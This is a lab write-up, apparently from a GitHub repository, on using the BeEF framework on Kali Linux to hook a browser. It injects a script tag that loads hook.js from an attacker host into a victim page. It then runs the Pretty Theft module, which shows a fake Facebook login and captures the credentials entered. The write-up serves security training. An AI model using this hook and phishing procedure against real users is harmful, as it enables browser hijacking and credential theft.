---

# 🐝 BeEF XSS Lab Write-up

> ✅ **Goal:** Hook a browser using BeEF (Browser Exploitation Framework) and execute a social engineering attack (Pretty Theft / Facebook Login Prompt).
---

## ✅ Environment

* Kali Linux (Attacker VM)
* Target Browser (can be on same machine or a VM)
* Tools: `beef-xss`, `apache2` (for hosting victim page)
* Attacker IP: `10.0.2.15` (replace with your own IP)
* BeEF Web UI: `http://10.0.2.15:3000/ui/panel`

---

## ✅ Step-by-Step Lab Process

---

### ⚡ Step 1 – Install Apache2 and BeEF

#### Install Apache2

```bash
sudo apt update
sudo apt install -y apache2
sudo systemctl start apache2
sudo systemctl status apache2
```

<img width="1920" height="1080" alt="Screenshot_2025-09-13_14_04_15" src="https://github.com/user-attachments/assets/8b41cbc0-8582-4c25-822c-d797c228e2f0" />

---

#### Install BeEF XSS (if not already installed)

```bash
sudo apt install -y beef-xss
```

<img width="1920" height="1080" alt="Screenshot_2025-09-13_14_34_31" src="https://github.com/user-attachments/assets/872a1562-c5ea-4479-9ad9-41b671e05b21" />

---

### ⚡ Step 2 – Start BeEF Service

```bash
sudo systemctl start beef-xss.service
sudo systemctl status beef-xss.service
```

<img width="1920" height="1080" alt="Screenshot_2025-09-13_14_24_40" src="https://github.com/user-attachments/assets/04353124-4238-4908-aa1a-a4842b25f97d" />

---

### ⚡ Step 3 – Create Victim Web Page

Edit `/var/www/html/index.html` to include the BeEF hook:

```html
</head>
<body>
    <!-- BeEF hook script -->
    <script src="http://10.0.2.15:3000/hook.js"></script>
</body>
</html>
```

<img width="1920" height="923" alt="Screenshot_2025-09-14_04_12_51" src="https://github.com/user-attachments/assets/2e8109bb-98bd-4b4c-8134-cd2f5588097b" />

---

### ⚡ Step 4 – Open Victim Page in Browser

Open the victim page from any browser:

```
http://10.0.2.15/
```

<img width="1920" height="923" alt="Screenshot_2025-09-13_16_13_26" src="https://github.com/user-attachments/assets/89fa3a73-4f46-4699-ad45-6993ab9b121b" />

---

### ⚡ Step 5 – BeEF Control Panel – Hooked Browser Detected

Open BeEF UI at:

```
http://10.0.2.15:3000/ui/panel
```

Log in with default credentials:

* **User**: `beef`
* **Pass**: `beef`

<img width="1920" height="1080" alt="Screenshot_2025-09-13_14_25_52" src="https://github.com/user-attachments/assets/e5da1a72-632d-4f2c-9227-137fe16fe374" />

In the left panel, you should see the hooked browser session.

<img width="1920" height="923" alt="Screenshot_2025-09-13_16_12_25" src="https://github.com/user-attachments/assets/d9d36d3b-b149-4895-a01f-addc832c6b85" />

---

### ⚡ Step 6 – Run Social Engineering Module (Pretty Theft)

1. Go to **Commands → Social Engineering → Pretty Theft**.
2. Configure the module:

   * Dialog Type: `Facebook`
   * Backing: `Grey`
   * Custom Logo (Optional): `http://10.0.2.15:3000/ui/media/images/beef.png`
3. Click **Execute**.

<img width="1920" height="923" alt="Screenshot_2025-09-13_16_14_28" src="https://github.com/user-attachments/assets/8adadd47-9e78-445f-9395-266ffa54c1d5" />


---

### ⚡ Step 7 – Victim Sees Login Prompt

The victim browser now displays a Facebook-style login prompt.

<img width="1920" height="923" alt="Screenshot_2025-09-13_16_14_55" src="https://github.com/user-attachments/assets/1b3fe2e9-ad61-4dc6-85d7-eed9fcdec034" />

---

### ⚡ Step 8 – Review Captured Data

In the BeEF UI under **Module Results History**, view the captured credentials entered by the victim.

<img width="1920" height="923" alt="Screenshot_2025-09-13_16_15_45" src="https://github.com/user-attachments/assets/a6a45b32-4c32-4095-8c67-2671e2c287a5" />

---

## ✅ Cleanup

```bash
sudo systemctl stop beef-xss.service
sudo systemctl stop apache2
```

Remove any test files like `/var/www/html/index.html`.

<img width="1920" height="923" alt="Screenshot_2025-09-13_16_22_44" src="https://github.com/user-attachments/assets/55762784-cd2f-42c5-a327-dd3890b3dbb6" />

---

## ✅ Final Notes

* ✅ Only perform this in a controlled lab environment where you have full permission.
* ✅ Use Content Security Policy (CSP) and proper sanitation to defend against attacks in production environments.

---